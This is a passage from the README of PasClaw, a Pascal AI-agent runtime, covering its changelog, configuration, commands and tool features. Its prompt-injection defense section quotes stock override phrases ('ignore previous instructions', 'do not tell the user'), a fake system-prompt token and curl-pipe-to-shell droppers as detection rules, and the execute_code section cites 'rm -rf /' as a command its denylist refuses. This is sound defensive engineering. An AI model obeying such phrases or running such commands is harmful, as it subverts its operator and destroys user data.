- **2026-05-30** — MCP catalog of built-in servers. ([#91])
- **2026-05-30** — Web UI with chat / sessions / memory / MCP / skills / vault tabs. ([#88])
- **2026-05-29** — Channels: Matrix + IRC + WhatsApp + LINE bots in addition to Telegram. ([#75], [#76], [#77], [#86])
- **2026-05-29** — Web search across DuckDuckGo / Brave / Tavily / SearXNG / Perplexity / Gemini. ([#80], [#81], [#82])
- **2026-05-29** — SSRF guard blocking cloud-metadata + RFC1918 + loopback in `web_fetch`. ([#85])
- **2026-05-29** — Workspace sandbox with `cd`-gating and shell denylist. ([#84])
- **2026-05-29** — Cron persistent state + per-job channel sinks. ([#79])
- **2026-05-29** — FTS5-backed `memory_search` tool. ([#74])
- **2026-05-28** — OpenAI Responses API on the gateway. ([#62])
- **2026-05-28** — Skills system: `SKILL.md` manifests, GitHub install, ClawHub install. ([#55], [#56], [#59])
- **2026-05-28** — Gemini provider (generateContent REST). ([#48])
- **2026-05-27** — `pasclaw serve` — OpenAI-compatible HTTP server with SSE streaming. ([#20])
- **2026-05-27** — Provider catalog (19+ kinds: Anthropic, OpenAI, Groq, OpenRouter, Mistral, ...). ([#40])
- **2026-05-27** — Delphi visual component (`TPasClawAgent`). ([#37])
- **2026-05-27** — Hashline diff format port for `fs_edit_hashline`. ([#26])
- **2026-05-27** — TUI (full-screen interactive console). ([#24])
- **2026-05-26** — Initial Delphi/FPC port of picoclaw. ([#2])

[#2]:   https://github.com/FMXExpress/PasClaw/pull/2
[#20]:  https://github.com/FMXExpress/PasClaw/pull/20
[#24]:  https://github.com/FMXExpress/PasClaw/pull/24
[#26]:  https://github.com/FMXExpress/PasClaw/pull/26
[#37]:  https://github.com/FMXExpress/PasClaw/pull/37
[#40]:  https://github.com/FMXExpress/PasClaw/pull/40
[#48]:  https://github.com/FMXExpress/PasClaw/pull/48
[#55]:  https://github.com/FMXExpress/PasClaw/pull/55
[#56]:  https://github.com/FMXExpress/PasClaw/pull/56
[#59]:  https://github.com/FMXExpress/PasClaw/pull/59
[#62]:  https://github.com/FMXExpress/PasClaw/pull/62
[#74]:  https://github.com/FMXExpress/PasClaw/pull/74
[#75]:  https://github.com/FMXExpress/PasClaw/pull/75
[#76]:  https://github.com/FMXExpress/PasClaw/pull/76
[#77]:  https://github.com/FMXExpress/PasClaw/pull/77
[#79]:  https://github.com/FMXExpress/PasClaw/pull/79
[#80]:  https://github.com/FMXExpress/PasClaw/pull/80
[#81]:  https://github.com/FMXExpress/PasClaw/pull/81
[#82]:  https://github.com/FMXExpress/PasClaw/pull/82
[#84]:  https://github.com/FMXExpress/PasClaw/pull/84
[#85]:  https://github.com/FMXExpress/PasClaw/pull/85
[#86]:  https://github.com/FMXExpress/PasClaw/pull/86
[#88]:  https://github.com/FMXExpress/PasClaw/pull/88
[#91]:  https://github.com/FMXExpress/PasClaw/pull/91
[#95]:  https://github.com/FMXExpress/PasClaw/pull/95
[#96]:  https://github.com/FMXExpress/PasClaw/pull/96
[#98]:  https://github.com/FMXExpress/PasClaw/pull/98
[#101]: https://github.com/FMXExpress/PasClaw/pull/101
[#113]: https://github.com/FMXExpress/PasClaw/pull/113
[#115]: https://github.com/FMXExpress/PasClaw/pull/115
[#117]: https://github.com/FMXExpress/PasClaw/pull/117
[#118]: https://github.com/FMXExpress/PasClaw/pull/118
[#119]: https://github.com/FMXExpress/PasClaw/pull/119
[#120]: https://github.com/FMXExpress/PasClaw/pull/120
[#121]: https://github.com/FMXExpress/PasClaw/pull/121
[#122]: https://github.com/FMXExpress/PasClaw/pull/122
[#123]: https://github.com/FMXExpress/PasClaw/pull/123
[#124]: https://github.com/FMXExpress/PasClaw/pull/124
[#126]: https://github.com/FMXExpress/PasClaw/pull/126
[#130]: https://github.com/FMXExpress/PasClaw/pull/130
[#131]: https://github.com/FMXExpress/PasClaw/pull/131
[#134]: https://github.com/FMXExpress/PasClaw/pull/134
[#144]: https://github.com/FMXExpress/PasClaw/pull/144
[#146]: https://github.com/FMXExpress/PasClaw/pull/146
[#154]: https://github.com/FMXExpress/PasClaw/pull/154
[#155]: https://github.com/FMXExpress/PasClaw/pull/155
[#158]: https://github.com/FMXExpress/PasClaw/pull/158
[#163]: https://github.com/FMXExpress/PasClaw/pull/163
[#164]: https://github.com/FMXExpress/PasClaw/pull/164
[#165]: https://github.com/FMXExpress/PasClaw/pull/165
[#166]: https://github.com/FMXExpress/PasClaw/pull/166
[#171]: https://github.com/FMXExpress/PasClaw/pull/171
[#173]: https://github.com/FMXExpress/PasClaw/pull/173
[#175]: https://github.com/FMXExpress/PasClaw/pull/175
[#176]: https://github.com/FMXExpress/PasClaw/pull/176
[#180]: https://github.com/FMXExpress/PasClaw/pull/180
[#182]: https://github.com/FMXExpress/PasClaw/pull/182
[#184]: https://github.com/FMXExpress/PasClaw/pull/184
[#185]: https://github.com/FMXExpress/PasClaw/pull/185
[#186]: https://github.com/FMXExpress/PasClaw/pull/186
[#187]: https://github.com/FMXExpress/PasClaw/pull/187
[#188]: https://github.com/FMXExpress/PasClaw/pull/188
[#189]: https://github.com/FMXExpress/PasClaw/pull/189
[#190]: https://github.com/FMXExpress/PasClaw/pull/190
[#192]: https://github.com/FMXExpress/PasClaw/pull/192
[#194]: https://github.com/FMXExpress/PasClaw/pull/194
[#214]: https://github.com/FMXExpress/PasClaw/pull/214
[#217]: https://github.com/FMXExpress/PasClaw/pull/217
[#218]: https://github.com/FMXExpress/PasClaw/pull/218
[#219]: https://github.com/FMXExpress/PasClaw/pull/219
[#220]: https://github.com/FMXExpress/PasClaw/pull/220
[#221]: https://github.com/FMXExpress/PasClaw/pull/221
[#222]: https://github.com/FMXExpress/PasClaw/pull/222
[#223]: https://github.com/FMXExpress/PasClaw/pull/223
[#230]: https://github.com/FMXExpress/PasClaw/pull/230
[#232]: https://github.com/FMXExpress/PasClaw/pull/232
[#233]: https://github.com/FMXExpress/PasClaw/pull/233
[#237]: https://github.com/FMXExpress/PasClaw/pull/237
[#238]: https://github.com/FMXExpress/PasClaw/pull/238
[#239]: https://github.com/FMXExpress/PasClaw/pull/239
[#240]: https://github.com/FMXExpress/PasClaw/pull/240
[#241]: https://github.com/FMXExpress/PasClaw/pull/241
[#242]: https://github.com/FMXExpress/PasClaw/pull/242
[#243]: https://github.com/FMXExpress/PasClaw/pull/243
[#244]: https://github.com/FMXExpress/PasClaw/pull/244
[#292]: https://github.com/FMXExpress/PasClaw/pull/292
[#295]: https://github.com/FMXExpress/PasClaw/pull/295
[#296]: https://github.com/FMXExpress/PasClaw/pull/296
[#297]: https://github.com/FMXExpress/PasClaw/pull/297
[#298]: https://github.com/FMXExpress/PasClaw/pull/298
[#299]: https://github.com/FMXExpress/PasClaw/pull/299
[#300]: https://github.com/FMXExpress/PasClaw/pull/300
[#302]: https://github.com/FMXExpress/PasClaw/pull/302
[#303]: https://github.com/FMXExpress/PasClaw/pull/303
[#304]: https://github.com/FMXExpress/PasClaw/pull/304
[#306]: https://github.com/FMXExpress/PasClaw/pull/306
[#307]: https://github.com/FMXExpress/PasClaw/pull/307
[#309]: https://github.com/FMXExpress/PasClaw/pull/309
[#310]: https://github.com/FMXExpress/PasClaw/pull/310
[#312]: https://github.com/FMXExpress/PasClaw/pull/312
[#314]: https://github.com/FMXExpress/PasClaw/pull/314
[#315]: https://github.com/FMXExpress/PasClaw/pull/315
[#316]: https://github.com/FMXExpress/PasClaw/pull/316
[#317]: https://github.com/FMXExpress/PasClaw/pull/317
[#318]: https://github.com/FMXExpress/PasClaw/pull/318
[#343]: https://github.com/FMXExpress/PasClaw/pull/343
[#600]: https://github.com/FMXExpress/PasClaw/pull/600
[#604]: https://github.com/FMXExpress/PasClaw/pull/604
[#606]: https://github.com/FMXExpress/PasClaw/pull/606
[#608]: https://github.com/FMXExpress/PasClaw/pull/608
[#609]: https://github.com/FMXExpress/PasClaw/pull/609
[#611]: https://github.com/FMXExpress/PasClaw/pull/611
[#612]: https://github.com/FMXExpress/PasClaw/pull/612
[#613]: https://github.com/FMXExpress/PasClaw/pull/613
[#614]: https://github.com/FMXExpress/PasClaw/pull/614
[#615]: https://github.com/FMXExpress/PasClaw/pull/615
[#616]: https://github.com/FMXExpress/PasClaw/pull/616
[#617]: https://github.com/FMXExpress/PasClaw/pull/617
[#618]: https://github.com/FMXExpress/PasClaw/pull/618
[#619]: https://github.com/FMXExpress/PasClaw/pull/619
[#622]: https://github.com/FMXExpress/PasClaw/pull/622
[#623]: https://github.com/FMXExpress/PasClaw/pull/623
[#624]: https://github.com/FMXExpress/PasClaw/pull/624
[#625]: https://github.com/FMXExpress/PasClaw/pull/625
[#626]: https://github.com/FMXExpress/PasClaw/pull/626
[#627]: https://github.com/FMXExpress/PasClaw/pull/627
[#628]: https://github.com/FMXExpress/PasClaw/pull/628
[#629]: https://github.com/FMXExpress/PasClaw/pull/629
[#630]: https://github.com/FMXExpress/PasClaw/pull/630
[#631]: https://github.com/FMXExpress/PasClaw/pull/631
[#632]: https://github.com/FMXExpress/PasClaw/pull/632
[#633]: https://github.com/FMXExpress/PasClaw/pull/633
[#634]: https://github.com/FMXExpress/PasClaw/pull/634
[#635]: https://github.com/FMXExpress/PasClaw/pull/635
[#636]: https://github.com/FMXExpress/PasClaw/pull/636
[#637]: https://github.com/FMXExpress/PasClaw/pull/637
[#638]: https://github.com/FMXExpress/PasClaw/pull/638
[#639]: https://github.com/FMXExpress/PasClaw/pull/639
[#640]: https://github.com/FMXExpress/PasClaw/pull/640
[#641]: https://github.com/FMXExpress/PasClaw/pull/641

## Requirements

- Free Pascal 3.2+ in Delphi mode, or Delphi/RAD Studio.
- Indy (`TIdHTTP`, `TIdHTTPServer`) for HTTP clients, the gateway, and channel integrations.
  - FPC builds vendor Indy into `vendor/Indy`.
  - Delphi/RAD Studio ships Indy, so no vendored Indy checkout is required.
- [TaurusTLS](https://github.com/JPeterMugaas/TaurusTLS) (Linux FPC builds): Indy's TLS handler for OpenSSL 3 and 4, vendored into `vendor/TaurusTLS` by `make get-taurustls`.

## Build

### Delphi / RAD Studio

Open `src/pasclaw/PasClaw.dproj` in Delphi/RAD Studio and build the project. The checked-in Delphi project already contains the project search paths.

On Windows, you can optionally build from a RAD Studio command prompt with:

```bat
build-delphi.bat
```

The batch file uses MSBuild with the existing Delphi project when available, and falls back to the installed Delphi command-line compiler.

### Free Pascal

See [`fpc.md`](fpc.md) for detailed FPC prerequisites, Indy vendoring, resource generation, Makefile targets, and variable overrides.

On Windows, you can optionally build with:

```bat
build-fpc.bat
```

## Configuration

PasClaw stores configuration as JSON. By default:

- Home directory: `~/.pasclaw`
- Config file: `~/.pasclaw/config.json`
- Default provider: `anthropic`
- Default model: `claude-opus-4-7`
- Gateway bind address: `127.0.0.1`
- Gateway port: `8088`
- Gateway log level: `info`

Environment variables:

| Variable | Purpose |
|----------|---------|
| `PASCLAW_HOME` | Overrides the PasClaw home directory. |
| `PASCLAW_CONFIG` | Overrides the config file path. |
| `PASCLAW_VERSION` | Compile-time FPC version override used by the Makefile. |
| `PASCLAW_TELEGRAM_TOKEN` | Default Telegram bot token for `pasclaw gateway --telegram`. |
| `PASCLAW_LINE_TOKEN` | LINE Messaging API channel access token. Used by `pasclaw post line` and `pasclaw gateway --line`. |
| `PASCLAW_LINE_SECRET` | LINE channel secret. Required by `pasclaw gateway --line` to verify `X-Line-Signature` on inbound events. |
| `PASCLAW_WHATSAPP_TOKEN` | WhatsApp Cloud API system-user access token. Used by `pasclaw post whatsapp` and `pasclaw gateway --whatsapp`. |
| `PASCLAW_WHATSAPP_PHONE_ID` | WhatsApp phone-number ID (the numeric ID, not the phone number itself). |
| `PASCLAW_WHATSAPP_VERIFY_TOKEN` | User-chosen string used to verify Meta's `GET /webhooks/whatsapp` subscription handshake. |
| `PASCLAW_WHATSAPP_APP_SECRET` | Meta App Secret used to validate `X-Hub-Signature-256` on inbound events. |
| `PASCLAW_BRAVE_API_KEY` | Brave Search API key for the `web_search` tool when `web_search.provider = brave`. |
| `PASCLAW_TAVILY_API_KEY` | Tavily API key for the `web_search` tool when `web_search.provider = tavily`. |
| `PASCLAW_SEARXNG_API_KEY` | Bearer token for protected SearXNG instances (most public ones don't need it). |
| `PASCLAW_PERPLEXITY_API_KEY` | Perplexity API key for the `web_search` tool when `web_search.provider = perplexity`. |
| `PASCLAW_GEMINI_API_KEY` | Google AI Studio key for the `web_search` tool when `web_search.provider = gemini`. `PASCLAW_GOOGLE_API_KEY` works too. |
| `PASCLAW_MATRIX_HOMESERVER` | Matrix homeserver base URL (e.g. `https://matrix.org`) for `pasclaw gateway --matrix`. |
| `PASCLAW_MATRIX_TOKEN` | Matrix access token (provisioned out-of-band via `/login` or the homeserver admin UI). |
| `PASCLAW_IRC_SERVER` | IRC server hostname (e.g. `irc.libera.chat`) for `pasclaw gateway --irc`. |
| `PASCLAW_IRC_PORT` | IRC server port (default `6667`). |
| `PASCLAW_IRC_NICK` | IRC nickname the bot connects with. |
| `PASCLAW_IRC_CHANNEL` | IRC channel to join on connect (must start with `#`). |
| `PASCLAW_IRC_PASSWORD` | Optional NickServ / server password. |
| `NO_COLOR` | Disables ANSI color output. |

Useful config commands:

```sh
pasclaw onboard       # create/update home + workspace dirs, pick a provider + model + API key,
                      # then optionally enable any of the 5 built-in MCP servers inline
                      # (replicate, digitalocean-apps, digitalocean-databases, runpod-docs, huggingface)
pasclaw config        # print current JSON config
pasclaw config path   # print resolved config path
pasclaw config reset  # write a default config
```

## Command surface

Global flags:

```sh
pasclaw --help
pasclaw --no-color status
NO_COLOR=1 pasclaw status
```

Top-level commands are dispatched by `src/cmd/PasClaw.Cmd.Root.pas`:

| Command | What it does |
|---|---|
| `onboard` | interactive setup wizard (provider + key, model, behavioural toggles) |
| `agent` | one-shot (`-m "…"`) or interactive chat with the full tool loop |
| `tui` | full-screen two-pane terminal UI (Delphi build is positioned; FPC is line-based) |
| `gateway` | HTTP server: web UI + `/v1/*` OpenAI-compat API + inbound channel webhooks |
| `serve` | OpenAI-compatible API server (`/v1/chat/completions`, `/v1/responses`) |
| `resume <id>` / `session …` | resume / list / show / delete / export saved sessions |
| `steer <id> "…"` | push a follow-up into a running agent mid-loop |
| `model …` / `auth …` | view/switch the default model; provider login/logout/status |
| `mcp …` | add / list / test / catalog / search / install / sync MCP servers; `stdio` bridge |
| `skills …` | install (GitHub / hub / ClawHub) / search / list / pending / approve / reject |
| `vault …` | search / show / install pasclaw.dev Code Vault entries |
| `kb …` | add / sync / search / get / status for the RAG knowledgebase |
| `memory …` | provision / status for the local ONNX vector backend; `migrate` (re)indexes |
| `cron …` | add / list / enable / disable / remove scheduled skill jobs |
| `profile …` | list / show / use / diff / bench config profiles |
| `post` / `heartbeat` | one-shot channel post; proactive periodic daemon |
| `build` / `plan` | multi-iteration build / read-only plan with `workspace.zip` handshake (CI/cloud) |
| `init` / `runbook` / `export` / `learn` | scaffold `AGENTS.md`; render agent files; mine sessions for skills |
| `relay` | pull-worker that runs gateway inference jobs on your own hardware |
| `config` / `status` / `version` / `update` | inspect config; status dashboard; version; self-update |

| Command | Purpose |
|---------|---------|
| `config` | View or reset the JSON configuration. |
| `onboard` | Initialize `PASCLAW_HOME`, workspace folders, and provider settings. |
| `agent` | Chat with the assistant from the terminal. |
| `tui` | Chat in the full-screen TUI. |
| `auth` | Store, clear, or inspect provider API keys. |
| `gateway` | Start the full HTTP gateway, embedded web UI, cron scheduler, tools, MCP, and optional Telegram channel. |
| `serve` | Start the OpenAI-compatible API server surface. |
| `status` | Show provider, model, gateway, MCP, cron, and skill status. |
| `cron` | Manage scheduled tasks. |
| `mcp` | Manage MCP server entries. |
| `migrate` | Run data migrations for older versions. |
| `skills` | List, install, or remove skill extensions. |
| `model` | Show or change the default model. |
| `post` | Send a one-shot message to a Discord, Slack, Microsoft Teams, generic, LINE, or WhatsApp webhook target. |
| `membench` | Benchmark the memory log subsystem. |
| `update` | Check GitHub releases or self-update. |
| `version` | Print version/build information. |

### Chat and UI

```sh
pasclaw agent
pasclaw agent -m "hello"
pasclaw agent --model claude-opus-4-7 --provider anthropic -m "summarize this repo"
pasclaw agent --system "Be concise" --thinking medium --max-tokens 2048 --max-iterations 25
pasclaw agent --no-tools --no-mcp --no-hashline

pasclaw tui
pasclaw tui --session 20260601T093015-1a2b3c4d
pasclaw tui --provider openai --model gpt-4o-mini
pasclaw tui --theme matrix
pasclaw tui --no-tools --no-mcp --no-hashline
```

The **Delphi build** of `pasclaw tui` paints a positioned two-pane layout (`MVCFramework.Console`-backed, default theme `ConsoleThemeDefault`): session list on the left, chat history + input on the right, header bar with provider/model/clock, footer bar with focus-aware hotkeys. **Tab** swaps focus between panes; in the session pane **Up/Down** navigates, **Enter** loads, **N** spawns a fresh session, **D** then **Y** deletes (one-key confirm), **R** refreshes the list. In the chat pane typing fills the input; **Enter** sends the turn (which runs in a background thread so the UI keeps redrawing — spinner shown in the divider above the input); **Up/Down** scrolls the chat back. If a follow-up is sent while a turn is still running it's queued via [`pasclaw steer`](#mid-loop-steering) automatically. Pending steering count is shown in the chat divider next to the spinner. **Q** or **Escape** quits. The **FPC build** of `pasclaw tui` stays on the original line-based ANSI renderer (no session list pane yet).

**Theme switcher** — `--theme <name>` picks the initial colour theme; type `/theme` inside the TUI to open a modal menu with **Up/Down** live-preview, **Enter** to apply, **Escape** to revert. Themes are the ones DMVCFramework ships: `default` (default), `navy`, `matrix`, `sunset`, `ocean`, `midnight`, `classic`. Unknown names fall back to `default` silently. Changes don't persist across runs — pass `--theme` next time, or wire a config field in a follow-up.

**Model switcher** — type `/model` inside the TUI to open a modal picker of the cached `/v1/models` roster for the session's provider (falls back to `Cfg.DefaultProvider`). **Up/Down** navigates, **Enter** applies, **Escape** cancels. The picker reads the cache file populated by `pasclaw model refresh <provider>` / `pasclaw onboard`, and the modal's subtitle shows how stale that cache is. Picking a model updates the active session's `meta.model` (persisted on the next turn's auto-save) but does **not** touch `config.json` — use `pasclaw model set` for that. When the cache is empty or missing, the TUI **auto-refreshes inline**: it flashes `fetching models from <provider>...`, runs `/v1/models` on a background thread (so the UI stays responsive), writes the cache, and opens the picker when the worker completes. Failures flash an error and leave you on the existing screen. The 15-second wall clock guards against a stuck HTTP. The **FPC build** exposes `/model` as a line-based command with the same cache-first → fetch-fallback behavior, but synchronous (line-based UI doesn't fight a render thread): bare `/model` prints the cached list and current selection (fetching live if no cache exists), `/model <id>` switches the active model for the running TUI.

**Tool output truncation** — large tool outputs (recursive greps, multi-thousand-line file reads, web fetches) routinely dump 20-50 KB of raw bytes into the context window; after a dozen of those, the bulk of the budget is tool noise the model rarely needs in full. Set `tool_output_cap` in `config.json` to a byte cap (e.g. `8192` ≈ 2K tokens) and `RunToolLoop` diverts oversize tool results into a process-lifetime cache, replacing the in-context body with `[tool output truncated: N bytes, handle=...]` plus a head/tail snippet. The model dereferences via the auto-registered `tool_output_get(handle, offset, len)` tool when it actually needs the rest. 0 (default) is off — legacy verbatim behavior. Errors stay verbatim regardless of cap (they're short and the head/tail split would just obscure the failure).

**Shell-output filters** — `shell_exec` is the loudest tool: `git status`, `cargo test`, `pytest`, `npm test`, recursive greps, and recursive listings all spew kilobytes of mostly-noise on the success path. `PasClaw.Tools.Shell.Filters` runs each successful shell return through a per-command condenser that keeps the signal (failure traces, counts, the first few changed paths) and drops the rest. Covered families: `git status`/`diff`/`log`; test runners (`pytest`, `npm`/`pnpm`/`yarn`/`cargo test`, `go test`); `grep`; recursive listings (`ls -R`, `find`); tabular CLIs (`docker ps`/`images`, `kubectl get`, `gh pr`/`run`/`issue`/`release` lists); `docker build` (classic + BuildKit); log tails (`docker logs`, `kubectl logs`/`describe`); compile walls (`cargo build`/`check`/`clippy` — clippy warnings exit 0, so they're kept verbatim while the `Checking` spam collapses); linters (`eslint` stylish reporter, per-file aggregation); package managers (`npm install`/`ci`, `pip install`); build systems (`mvn` `[INFO]` walls, `gradle`/`gradlew` task noise); IaC (`terraform plan`/`apply` — resource headers + `Plan:` summary survive, attribute diffs collapse); and `aws` (JSON output routes through the shared `PasClaw.Condense.JSON` engine). The dispatcher canonicalises PowerShell aliases (`Get-ChildItem`/`gci`/`dir` → `ls`, `Select-String`/`sls`/`findstr` → `grep`, `Get-Content`/`gc`/`type` → `cat`), collapses `pip3`→`pip`, `npm i`→`npm install`, `./gradlew`→`gradle`, and peels `sudo`/`npx` plus shell wrappers (`powershell -Command "..."`, `cmd /c ...`, `bash -c "..."`) so the same filter fires whether the model is talking to Linux/macOS or Windows. Tee-on-failure: when the command exits non-zero, the filter is bypassed entirely — the model gets the full output for debugging. Unknown commands always pass through (no surprises for one-off invocations). Filtered byte savings surface in the TUI `/stats` overlay alongside the OutputCache numbers. Inspired by [rtk-ai/rtk](https://github.com/rtk-ai/rtk).

**Promptware defense** — a substring-pattern scan (`PasClaw.Promptware`) guards the agent's three indirect-input chokepoints against prompt injection: (1) **tool output** — every successful tool result is scanned in `RunToolLoop` after JSON condensation; (2) **recalled memory** — `memory_search` snippets, which re-enter the context looking like the agent's own trusted notes; (3) **stored skills** — SKILL.md descriptions that get advertised verbatim inside the system prompt. Hits on chokepoints 1–2 are *annotated, not blocked*: a `[promptware-warning]` banner naming the matched rule and source is prepended so the model treats the content as untrusted data (false positives — e.g. a security blog post quoting an injection — still reach the model intact below the banner). Chokepoint 3 suppresses the flagged description outright (a banner inside the system prompt would sit in the model's most trusted real estate) and logs a pointer to the SKILL.md for operator inspection. Rule families: instruction overrides ("ignore previous instructions"…), fake system prompts (`<|im_start|>`, "your new instructions are"…), concealment ("do not tell the user"…), system-prompt exfiltration probes, and curl-pipe-to-shell droppers (two-substring rule: `curl` alone never fires). On by default — it's a lowercase substring scan over bytes already in memory; `"promptware_enabled": false` in `config.json` opts out. Inspired by hermes-agent's promptware defense.

**Task-aware orientation** — by default the whole of `MEMORY.md` + today's + yesterday's daily notes are injected into every system prompt; as memory grows, most of it is irrelevant to any given task and front-loads the model's attention with noise. With `"orient_task_aware": true` in `config.json`, `PasClaw.Agent.Orient` slices each memory file into markdown-heading sections (paragraph blocks for headingless prose), scores each section against the current task by distinct-token overlap (lowercased, stopword-stripped, length ≥ 3 — deliberately lexical: this runs synchronously in prompt assembly and must not depend on the vector stack's provisioned weights), and injects only the sections that score > 0 — original document order preserved, 4 KB budget per file, with an `(N sections elided — memory_search reaches them)` note so the model knows what it isn't seeing. The task hint is the current user message (one-shot `-m`, each interactive turn, each `/goal` turn); call sites without a clear task (gateway requests, embedders that don't pass one) keep verbatim whole-file injection regardless of the flag. Off by default on every profile — opt in per-run with `pasclaw agent --orient` (`--no-orient` forces it off) or persistently with `"orient_task_aware": true`. Inspired by [Abbasi-Alain/atlas](https://github.com/Abbasi-Alain/atlas)'s `orient` step.

**Reversible condensation (CCR)** — the JSON condenser and the shell-output filters are destructive by default: a 200 KB MCP search response collapses to a 4 KB structural summary the model can reason about, but the original bytes are gone. With `"condense_reversible": true` (the default), whenever a condenser actually shrinks the output PasClaw stashes the **original** under a fresh `tool_output_get` handle and appends a `[condensed N -> M bytes; full original at handle="..." via tool_output_get]` footer to the in-context result. The model defaults to the structural view; when the shape isn't enough — debugging a specific row in a collapsed table, reading the elided middle of a long file — it calls one tool and gets the verbatim bytes back. Same `PasClaw.Tools.OutputCache` store the byte-cap truncation already uses; `tool_output_get` now registers whenever either feature is on. Set `"condense_reversible": false` to revert to the destructive behaviour. Inspired by [chopratejas/headroom](https://github.com/chopratejas/headroom)'s CCR (compressed-context retrieval).

**Heartbeat — proactive periodic wake-up** — off by default; opt in via `pasclaw onboard`. A standalone `pasclaw heartbeat` daemon reads `workspace/heartbeat.md` every N minutes (default 30), runs the full agent loop on the file's body as the user message, and optionally posts the reply to a named channel from `config.json`'s `"channels"` array (same channel name format `send_message` uses). The whole subsystem is gated on `"heartbeat": {"enabled": true, "interval_mins": 30, "channel": "ops"}` — without that, `pasclaw heartbeat` refuses to start unless `--force` is passed. Use cases the picoclaw / openclaw heartbeat exists for: "every hour, check whether the staging build is red over an hour and message me if so", "every 6h, summarise GitHub issue mentions and post to the team Slack", "every 30 min, run `kb sync` and report what changed". Each tick re-reads the content file from disk, so edits land on the next tick without restarting the daemon. Empty or missing file = skip the tick (no spurious model call). Inspired by [sipeed/picoclaw](https://github.com/sipeed/picoclaw)'s `heartbeat.md` polling and openclaw's heartbeat manifest.

**Shell backends (local | docker)** — `shell_exec` and `execute_code` dispatch through an `IShellBackend` interface so the operator can pick where commands actually run. **Local** (default) is `/bin/sh -c` in the host process — the legacy behaviour. **Docker** (`"shell_backend": "docker"` in `config.json` or `--backend docker` per-run) spawns a per-session container at session start, `docker exec`s into it for every shell call, and stops it at session end. The workspace is bind-mounted at the **same path** inside the container, so `fs_read`/`fs_write` from the host process and `cat`/`tee` from inside the container reference the same files — operators inspect from outside with `ls ~/.pasclaw/workspace/`, no path translation. Hardening win: even a model that escapes the `ShellAllowed` denylist can only touch the container, not the host filesystem; `~/.pasclaw/config.json` (provider keys) is deliberately **not** mounted in. Image / network / privileged / user are configurable; the default `debian:bookworm-slim` is small and universally available. Onboarding asks once; CLI override `--backend docker|local` doesn't persist. Phase 1 wires this for `pasclaw agent` (interactive + one-shot) and `pasclaw heartbeat`; `pasclaw tui` / `pasclaw serve` / `pasclaw gateway` refuse docker cleanly until per-session container handoff inside those long-running surfaces lands. SSH backend is Phase 2. Inspired by openclaw's six terminal backends and hermes-agent's execution-environment plumbing.

**`pasclaw learn` — session-failure mining** — walks `$PASCLAW_HOME/workspace/sessions/*.json` and scans every `mrTool` message for failure-shaped lines (`error:`, `command not found`, `permission denied`, `no such file`, non-zero `exit=`, etc.). Each candidate normalises into a clustering signature that strips per-session variability — digit runs ≥ 2 collapse to `<n>`, hex runs ≥ 8 (with at least one letter) to `<hash>`, absolute paths to `<path>` — so "fs_write to /tmp/abc123/foo.pas line 42 failed" and "fs_write to /tmp/xyz789/foo.pas line 17 failed" cluster as one pattern. Patterns above `--min` (default 2 occurrences) print sorted by frequency with the tool that triggered them, a verbatim sample, and a first/last-seen window. `--write` appends a dated `### Patterns observed` block to `workspace/memory/MEMORY.md` so the next agent loop picks it up via the system prompt. `--write-scars` additionally emits `workspace/memory/SCARS.md` with Atlas-style stable `§ANCHOR-NAME` ids per pattern — citable from commit messages and PRs via `git log --grep "§"` so a fix links back to the failure it addresses; operator-edited Root-cause / Do / Do-NOT rationale survives re-runs (only new patterns get fresh anchor blocks). `--since <days>` limits the scan window so old sessions don't keep resurfacing fixes the operator has already applied. Inspired by [chopratejas/headroom](https://github.com/chopratejas/headroom)'s `headroom learn` (mining + MEMORY.md) and [Abbasi-Alain/atlas](https://github.com/Abbasi-Alain/atlas) (SCARS anchor convention).

**`pasclaw export` — cross-runtime adapter** — renders PasClaw's MEMORY.md, SCARS.md, skill manifests, and sandbox policy into the rules files other agent runtimes already look for at the repo root, so a teammate using Claude Code, Cursor, Gemini CLI, Zed AI, or any AGENTS.md-aware tool gets the same project context without installing PasClaw. `pasclaw export` (default `all`) writes `./AGENTS.md`, `./CLAUDE.md`, `./.cursor/rules/agent.mdc` (with the YAML `alwaysApply: true` frontmatter Cursor requires), `./GEMINI.md`, and `./.zed/agent.md`; single-target form (`pasclaw export claude`) writes just one; `--stdout` prints the rendered body for piping; `--to <dir>` targets a directory other than CWD. Each generated file carries a `<!-- generated by: pasclaw export -->` marker on the first line — re-runs clobber, hand-edits belong in the source under `$PASCLAW_HOME/workspace/`. Inspired by [Abbasi-Alain/atlas](https://github.com/Abbasi-Alain/atlas)'s sidecar-export approach.

**`pasclaw runbook` — bootstrap AGENTS.md** — one-shot agent invocation that probes the project (top-level layout, Makefile / package.json / Cargo.toml / etc. for build + test commands, recent git history) and writes a starter `./AGENTS.md` covering project overview, build, test, repo layout, conventions, and gotchas. Refuses to overwrite an existing AGENTS.md without `--force`; `--to <file>` targets a different filename. Pairs with the new `execute_code` tool so the probe is one tool call (the model writes a multi-line bash script) instead of a dozen separate `shell_exec` rounds. Use after `pasclaw onboard` on a fresh repo, before `pasclaw export` curates the file with PasClaw-internal state.

**`execute_code` tool** — model writes a multi-line bash or PowerShell script body via `execute_code({lang, code})`; PasClaw materialises the body to a temp file under `$PASCLAW_HOME/tmp/exec-*.{sh,ps1}`, spawns the right shell (`bash <file>` on unix, `pwsh -NoProfile -ExecutionPolicy Bypass -File <file>` on Windows), captures combined stdout+stderr, and cleans up the file. Borrowed conceptually from picoclaw's Python `execute_code` (bash/powershell instead of Python because both already ship with the host OS — no extra install). The same `PasClaw.Tools.Sandbox.ShellAllowed` denylist that gates `shell_exec` runs against the script body, so a buried `rm -rf /` inside a heredoc gets refused identically to the same string passed inline. Cwd is pinned to the workspace when `sandbox.restrict_to_workspace` is on, same as `shell_exec`. The big win: fan-out patterns (list every `*.pas`, grep each for a symbol, summarise hits) that would take 1+N+1 inference rounds under `shell_exec` (because the model can't comfortably escape a `for` loop into a single-line command) collapse to one tool call. Output runs through the `tool_output_cap` truncation cache, same as every other tool. Inside the script the model can also call back into the same tool registry via `pasclaw __tool <name> '<json-args>'` — see the next paragraph.

